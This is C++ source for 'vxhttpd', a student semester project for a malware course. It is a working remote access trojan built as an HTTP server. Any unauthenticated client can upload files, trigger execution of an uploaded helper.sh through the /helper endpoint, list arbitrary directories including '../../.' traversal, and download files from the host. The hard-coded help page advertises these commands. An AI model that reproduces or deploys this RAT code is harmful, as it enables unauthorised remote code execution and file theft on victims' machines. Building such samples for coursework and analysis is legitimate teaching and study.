// Author: Ben Prishtina
// Purpose: Semester Project
// Class: CAP 6135 Malware and Software Vulnerability and Analysis
#include "httpd.h"
#include "url.h"


ETS::vxhttpd::vxhttpd(ushort port_param)
:m_stop()
{
    port = port_param;
    server_sock = -1;   
}
void ETS::vxhttpd::runMultiThread(void)
{
    std::thread t1(&ETS::vxhttpd::run, this);
    t1.detach();
}
void ETS::vxhttpd::run(void)
{
    int client_sock = -1;
    
    struct sockaddr_in client_name;
    struct timeval timeout;
    fd_set readfds;

    socklen_t client_name_len = sizeof(client_name);
    int val = 1;
    timeout.tv_sec = 5; // 5 seconds timeout
    timeout.tv_usec = 0;

    setsockopt(server_sock, SOL_SOCKET, SO_REUSEADDR, &val, sizeof(int));
    setsockopt(server_sock, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(int));
    setsockopt(client_sock, SOL_SOCKET, SO_REUSEADDR, &val, sizeof(int));

    server_sock = startup(&port);
    while (!m_stop)
    {
        FD_ZERO(&readfds);
        FD_SET(server_sock, &readfds);

        int num_ready = select(server_sock + 1, &readfds, NULL, NULL, &timeout);
        if(num_ready > 0)
        {
            client_sock = accept(server_sock,
                    (struct sockaddr *)&client_name,
                    &client_name_len);
            if (client_sock == -1)
                error_die("accept");
    
            //accept_request(client_sock);
            std::thread accpt(&ETS::vxhttpd::accept_request, this, client_sock);
            accpt.detach();
        }
    }
    std::cout << "close client socket" << std::endl;
    std::cout << "close server socket" << std::endl;
    close(client_sock);
    close(server_sock);
}

void ETS::vxhttpd::accept_request(int client)
{
    char buf[1024];
    int numchars;
    char method[255];
    char url[255];
    char path[512];
    size_t i, j;
    std::string content_type;

    // 1. Read request line
    numchars = get_line(client, buf, sizeof(buf));

    // 2. Parse method
    i = 0; j = 0;
    while (!ISspace(buf[j]) && (i < sizeof(method) - 1))
        method[i++] = buf[j++];
    method[i] = '\0';

    // 3. Parse URL
    while (ISspace(buf[j]) && (j < sizeof(buf)))
        j++;

    i = 0;
    while (!ISspace(buf[j]) && (i < sizeof(url) - 1) && (j < sizeof(buf)))
        url[i++] = buf[j++];
    url[i] = '\0';

    // 4. Read headers
    int content_length = -1;

    do 
    {
        numchars = get_line(client, buf, sizeof(buf));
    
        if (strncasecmp(buf, "Content-Length:", 15) == 0) 
            content_length = atoi(buf + 15);
    
        if (strncasecmp(buf, "Content-Type:", 13) == 0)
        {
            content_type = buf + 13; // skip header name
            content_type.erase(0, content_type.find_first_not_of(" \t"));
        }
    
    } while ((numchars > 0) && strcmp("\n", buf));

    if (strcasecmp(method, "GET") && strcasecmp(method, "POST"))
    {
        printf("ERROR: unimplemented\n");
        printf("Discard Headers\n");
        printf("Method %s\n", method);
        unimplemented(client);
        printf("Executed unimplemented\n");

        close(client);
        printf("closed client\n");
        return;
    }

    if (strcasecmp(method, "POST") == 0) 
    {
        handle_post(client, url, content_length, content_type);
        close(client);
        return;
    }
    
    sprintf(path, "%s", url);
    if (path[strlen(path) - 1] == '/')
        strcat(path, "index.html");
    printf("%s\n", path);
    
    std::cout << "Served: serve_hardcoded client" << std::endl;
    serve_file(client, path);
    
    close(client);
    std::cout << "ACCEPT_REQUEST: END OF TASK" << std::endl;
}

void ETS::vxhttpd::handle_post(int client, const char* url, int content_length, const std::string& content_type)
{
    std::vector<char> body(content_length);
    int received = 0;
    std::string boundary;

    if (content_length <= 0) 
    {
        bad_request(client);
        return;
    }

    while (received < content_length) 
    {
        int n = recv(client, &body[received], content_length - received, 0);
        if (n <= 0) break;
        received += n;
    }

    size_t pos = content_type.find("boundary=");
    if (pos != std::string::npos)
    {
        boundary = content_type.substr(pos + 9);
        boundary.erase(boundary.find_last_not_of("\r\n") + 1);

        if (!boundary.empty() && (boundary.back() == '\n' || boundary.back() == '\r'))
            boundary.erase(boundary.find_last_not_of("\r\n") + 1);
    }

    std::cout << "Boundary: " << boundary << std::endl;

    // Convert body to string for parsing
    std::string body_str(body.begin(), body.end());
    
    // Build boundary markers
    std::string boundary_marker = "--" + boundary;
    std::string end_marker = boundary_marker + "--";
    
    // 1. Find start of file headers
    size_t header_start = body_str.find("Content-Disposition:");
    if (header_start == std::string::npos) 
    {
        bad_request(client);
        return;
    }
    
    // 2. Extract filename
    std::string filename = "default.jpg";
    size_t fname_pos = body_str.find("filename=\"", header_start);
    if (fname_pos != std::string::npos) 
    {
        fname_pos += 10;
        size_t fname_end = body_str.find("\"", fname_pos);
        if (fname_end != std::string::npos) {
            filename = body_str.substr(fname_pos, fname_end - fname_pos);
        }
    }
    
    // 3. Find start of file data (after empty line)
    size_t data_start = body_str.find("\r\n\r\n", header_start);
    if (data_start == std::string::npos) 
    {
        bad_request(client);
        return;
    }
    data_start += 4;
    
    // 4. Find end of file data (next boundary)
    size_t data_end = body_str.find(boundary_marker, data_start);
    if (data_end == std::string::npos) 
    {
        bad_request(client);
        return;
    }
    
    // Remove trailing CRLF before boundary
    if (data_end >= 2 && body_str[data_end - 2] == '\r' && body_str[data_end - 1] == '\n') 
    {
        data_end -= 2;
    }
    
    // 5. Extract file data (IMPORTANT: use vector for binary safety)
    size_t file_size = data_end - data_start;

    std::filesystem::create_directories("uploads");

    filename.erase(std::remove(filename.begin(), filename.end(), '\r'), filename.end());
    filename.erase(std::remove(filename.begin(), filename.end(), '\n'), filename.end());
    filename = std::filesystem::path(filename).filename().string();
    
    std::ofstream out("uploads/" + filename, std::ios::binary);
    if (!out) 
    {
        perror("file open");
        return;
    }
    std::cout << "Saving to: uploads/" << filename << std::endl;
    out.write(&body[data_start], file_size);
    out.close();
    
    std::cout << "Saved file: " << filename << " (" << file_size << " bytes)" << std::endl;
    
    // 6. Send response
    std::string response = "{\"uploader\":\"file uploaded successfully\"}";
    headers(client, "Content-Type: application/json\r\n", response.size());
    send(client, response.c_str(), response.size(), 0);
}

void ETS::vxhttpd::bad_request(int client)
{
    char buf[1024];

    sprintf(buf, "HTTP/1.0 400 BAD REQUEST\r\n");
    send(client, buf, sizeof(buf), 0);
    sprintf(buf, "Content-type: text/html\r\n");
    send(client, buf, sizeof(buf), 0);
    sprintf(buf, "\r\n");
    send(client, buf, sizeof(buf), 0);
    sprintf(buf, "<P>Your browser sent a bad request, ");
    send(client, buf, sizeof(buf), 0);
    sprintf(buf, "such as a POST without a Content-Length.\r\n");
    send(client, buf, sizeof(buf), 0);
}
void ETS::vxhttpd::cat(int client, FILE *resource)
{
    char buf[1024];

    fgets(buf, sizeof(buf), resource);
    while (!feof(resource))
    {
        send(client, buf, strlen(buf), 0);
        fgets(buf, sizeof(buf), resource);
    }
}
void ETS::vxhttpd::error_die(const char *sc)
{
    perror(sc);
    exit(1);
}
int ETS::vxhttpd::get_line(int sock, char *buf, int size)
{
    int i = 0;
    char c = '\0';
    int n;

    while ((i < size - 1) && (c != '\n'))
    {
        n = recv(sock, &c, 1, 0);
        /* DEBUG printf("%02X\n", c); */
        if (n > 0)
        {
            if (c == '\r')
            {
                n = recv(sock, &c, 1, MSG_PEEK);
                /* DEBUG printf("%02X\n", c); */
                if ((n > 0) && (c == '\n'))
                    recv(sock, &c, 1, 0);
                else
                    c = '\n';
            }
            buf[i] = c;
            i++;
        }
        else
            c = '\n';
    }
    buf[i] = '\0';

    return(i);
}
void ETS::vxhttpd::headers(int client, std::string contentType, int contentLength)
{
    std::string reply;  
    std::string tmp;
    std::string contentLengthstr;

    tmp = std::to_string(contentLength); //itoa equivalent
        
    contentLengthstr = "Content-Length: ";
    contentLengthstr = contentLengthstr + tmp + "\r\n";
    
    reply = "HTTP/1.1 200 OK\r\n";
    reply = reply + "Date: Wed, 09 Oct 2013 14:33:04 ET\r\n";
    reply = reply + SERVER_STRING;
    reply = reply + "Last-Modified: Wed, 09 Oct 2013 14:33:04 ET\r\n";
    reply = reply + "ETag: \"56d-9989200-1132c580\"\r\n";
    reply = reply + contentType;
    reply = reply + contentLengthstr;
    reply = reply + "Accept-Ranges: bytes\r\n";
    reply = reply + "Connection: close\r\n";
    reply = reply + "Access-Control-Allow-Origin: *\r\n"; // Allow requests from different domain port
    reply = reply + "\r\n";

    send(client, reply.c_str(), strlen(reply.c_str()), 0);
}
void ETS::vxhttpd::not_found(int client)
{
    char buf[1024];

    sprintf(buf, "HTTP/1.0 404 NOT FOUND\r\n");
    send(client, buf, strlen(buf), 0);
    sprintf(buf, SERVER_STRING);
    send(client, buf, strlen(buf), 0);
    sprintf(buf, "Content-Type: text/html\r\n");
    send(client, buf, strlen(buf), 0);
    sprintf(buf, "\r\n");
    send(client, buf, strlen(buf), 0);
    sprintf(buf, "<HTML><TITLE>Not Found</TITLE>\r\n");
    send(client, buf, strlen(buf), 0);
    sprintf(buf, "<BODY><P>The server could not fulfill\r\n");
    send(client, buf, strlen(buf), 0);
    sprintf(buf, "your request because the resource specified\r\n");
    send(client, buf, strlen(buf), 0);
    sprintf(buf, "is unavailable or nonexistent.\r\n");
    send(client, buf, strlen(buf), 0);
    sprintf(buf, "</BODY></HTML>\r\n");
    send(client, buf, strlen(buf), 0);
}
void ETS::vxhttpd::serve_file(int client, const char *filename)
{
    char buf[2024] = {0};
    std::vector<std::string> strings;
    std::vector<std::string> stringsArr;
    std::vector<std::string> stringsArr2;
    std::string content_type = "Content-Type: application/json; charset=ISO-8859-1\r\n";
    
    if(strcmp("/index.html", filename) == 0)
    {
        serve_hardcoded(client);
        std::cout << "served index.html" << std::endl;
    }
    else
    {
        std::string command(filename);
        ETS::url u(command);
        std::cout << "Protocol: " << u.protocol() << std::endl;
        std::cout << "Host: "  << u.host() << std::endl; 
        std::cout << "Path: "  << u.path() << std::endl; 
        std::cout << "Query: " << u.query() << std::endl;
        std::cout << "QueryArr: " << u.queryArr() << std::endl;
        std::cout << "QueryArr2: " << u.queryArr2() << std::endl;

        if(strcmp("/helper", filename) == 0)
        {
            pid_t pid = 0;
            pid = fork();
            if (pid == 0) 
            {
                struct stat st;
                printf("helper: I am the child.\n");
                if (stat("uploads/helper.sh", &st) == 0)
                {
                    // file exists safe to chmod
                    chmod("uploads/helper.sh", st.st_mode | S_IXUSR | S_IXGRP | S_IXOTH);
                }
                else
                {
                    perror("stat");  // file doesn't exist or inaccessible
                }
                //chmod("uploads/helper.sh", 0755);
                execl("uploads/helper.sh", "uploads/helper.sh", NULL);
                printf("helper: ERROR in exec(): \n");
                //errorflag |= -1;
                strcat(buf, "{\"helper\":\"exec error\"}");
            }
            if (pid > 0) 
            {
                printf("atpShm: I am the parent, and the child is %d.\n", pid);
                //std::string thepid(pid); 
                std::this_thread::sleep_for(std::chrono::milliseconds(3000));
                strcat(buf, "{\"helper\":\"success\"}");
                
            }
            if (pid < 0) 
            {
                printf("atpShm: In fork()\n");
                //errorflag |= -2;
                strcat(buf, "{\"helper\":\"fork error\"}");
            }
            headers(client, content_type, strlen(buf));
            send(client, buf, strlen(buf), 0);
        }
        else if("list" == u.path())
        {
            std::string buffer = "{ \"files\": [";
        
            bool first = true; 
            strings = u.extractparams(u.query());
            std::string dirname = "uploads";  // default
            
            try
            {
                dirname = strings.at(1);
            }
            catch (const std::out_of_range&)
            {
                std::cerr << "Missing directory param, using default\n";
            }
            if (!std::filesystem::exists(dirname))
            {
                std::string response = "{ \"error\": \"directory not found\" }";
                headers(client, "Content-Type: application/json\r\n", response.size());
                send(client, response.c_str(), response.size(), 0);
                return;
            } 
            
            for (const auto& entry : std::filesystem::directory_iterator(dirname))
            {
                if (!first)
                    buffer += ",";
                
                first = false;
        
                std::string name = entry.path().filename().string();
        
                buffer += "\"";
                buffer += name;
                buffer += "\"";
            }
        
            buffer += "] }";
        
            headers(client, "Content-Type: application/json\r\n", buffer.size());
            send(client, buffer.c_str(), buffer.size(), 0);
        }
        else if ("download" == u.path())
        {
            std::string dirname = "uploads";  // default
            std::string filename;
        
            try
            {
                strings = u.extractparams(u.query());
                stringsArr = u.extractparams(u.queryArr());
        
                // Expect: dir=xxx&file=yyy
                dirname = strings.at(1);
                filename = stringsArr.at(1);
            }
            catch (...)
            {
                std::cerr << "Bad query params\n";
            }
        
            if (filename.empty())
            {
                std::string response = "{ \"error\": \"missing filename\" }";
                headers(client, "Content-Type: application/json\r\n", response.size());
                send(client, response.c_str(), response.size(), 0);
                return;
            }
        
            // sanitize inputs
            dirname  = std::filesystem::path(dirname).filename().string();
            filename = std::filesystem::path(filename).filename().string();
        
            std::string fullpath = dirname + "/" + filename;
        
            std::cout << "Download request: " << fullpath << std::endl;
        
            if (!std::filesystem::exists(fullpath))
            {
                not_found(client);
                return;
            }
        
            std::ifstream in(fullpath, std::ios::binary);
            if (!in)
            {
                perror("file open");
                return;
            }
        
            // get size
            in.seekg(0, std::ios::end);
            size_t filesize = in.tellg();
            in.seekg(0, std::ios::beg);
        
            std::string content_type =
                "Content-Type: application/octet-stream\r\n"
                "Content-Disposition: attachment; filename=\"" + filename + "\"\r\n";
        
            headers(client, content_type, filesize);
        
            char buffer[4096];
            while (in.read(buffer, sizeof(buffer)))
                send(client, buffer, in.gcount(), 0);
        
            if (in.gcount() > 0)
                send(client, buffer, in.gcount(), 0);
        
            in.close();
        
            std::cout << "Sent file: " << fullpath << std::endl;
        }
        else
        {
            not_found(client);
            std::cout << "served NOT FOUND" << std::endl;
        }
    }
}
void ETS::vxhttpd::serve_hardcoded(int client)
{
    char buf[21024];
    std::string atpHelpStr = "\nCommands defined to allow remote access:<br>\n"
        "   http://masterbehar:8080/uploader POST command <br>\n"
        "&emsp; Note: I only implemented ONE POST, so really any POST would work <br>\n"
        "&emsp; &emsp;  even as simple as http://masterbehar:8080/blahh would work <br>\n"
        "&emsp; &emsp;  which is fine for this RAT, this would be a multi form data <br>\n"
        "&emsp; &emsp;  POST command, to enable to upload files to the target <br>\n"
        "GET commands: <br>\n"
        "   http://masterbehar:8080/helper<br>\n"
        "   http://masterbehar:8080/list?file=.<br>\n"
        "   http://masterbehar:8080/list?file=../../.<br>\n"
        "   http://masterbehar:8080/list?file=uploads<br>\n"
        "   http://masterbehar:8080/download?dir=uploads&file=file2download<br>\n";
    std::string content_type = "Content-Type: text/html; charset=UTF-8\r\n";

    strcpy(buf, "<!DOCTYPE html PUBLIC \"-//IETF//DTD HTML 2.0//EN\">\r\n");
    strcat(buf, "<HTML>\r\n");
    strcat(buf, "<HEAD>\r\n");
    strcat(buf, "<TITLE>\r\n");
    strcat(buf, "Remote Help \r\n");
    strcat(buf, "</TITLE>\r\n");
    strcat(buf, "</HEAD>\r\n");
    strcat(buf, "<BODY>\r\n");
    strcat(buf, "<H1>vxhttpd RAT server for CAP6135 semester project</H1>\r\n");
    strcat(buf, "<P>Default Hard Coded Page: please specify what you want to run"); 
    strcat(buf, "<P>RAT HTTPD commands:<br>\r\n");
    strcat(buf, atpHelpStr.c_str());
    strcat(buf, "</P>\r\n");
    strcat(buf, "</BODY>\r\n");
    strcat(buf, "</HTML>\r\n");
    
    headers(client, content_type, strlen(buf));
    send(client, buf, strlen(buf), 0);
}
int ETS::vxhttpd::startup(u_short *port)
{
    int httpd = 0;
    struct sockaddr_in name;

    httpd = socket(PF_INET, SOCK_STREAM, 0);
    if (httpd == -1)
        error_die("socket");
    memset(&name, 0, sizeof(name));
    name.sin_family = AF_INET;
    name.sin_port = htons(*port);
    name.sin_addr.s_addr = htonl(INADDR_ANY); //ipv4 address
    if (bind(httpd, (struct sockaddr *)&name, sizeof(name)) < 0) //bind to the port because I am the server
        error_die("bind");
    if (*port == 0)  // if dynamically allocating a port this is used when this Remote Access Tool is used as a Remote Access Trojan
    {
        socklen_t namelen = sizeof(name);
        if (getsockname(httpd, (struct sockaddr *)&name, &namelen) == -1)
            error_die("getsockname");
        *port = ntohs(name.sin_port);
    }
    if (listen(httpd, 115) < 0)
        error_die("listen");
    return(httpd);
}
void ETS::vxhttpd::unimplemented(int client)
{
    char buf[1024];

    
    strcpy(buf, "HTTP/1.0 501 Method Not Implemented\r\n"); 
    strcat(buf, SERVER_STRING); 
    strcat(buf, "Content-Type: text/html\r\n"); 
    strcat(buf, "\r\n");    
    strcat(buf, "<HTML><HEAD><TITLE>Method Not Implemented\r\n");   
    strcat(buf, "</TITLE></HEAD>\r\n"); 
    strcat(buf, "<BODY><P>HTTP request method not supported.\r\n"); 
    strcat(buf, "</BODY></HTML>\r\n");
    send(client, buf, strlen(buf), 0);
}
void ETS::vxhttpd::stop()
{
    m_stop = true;
}

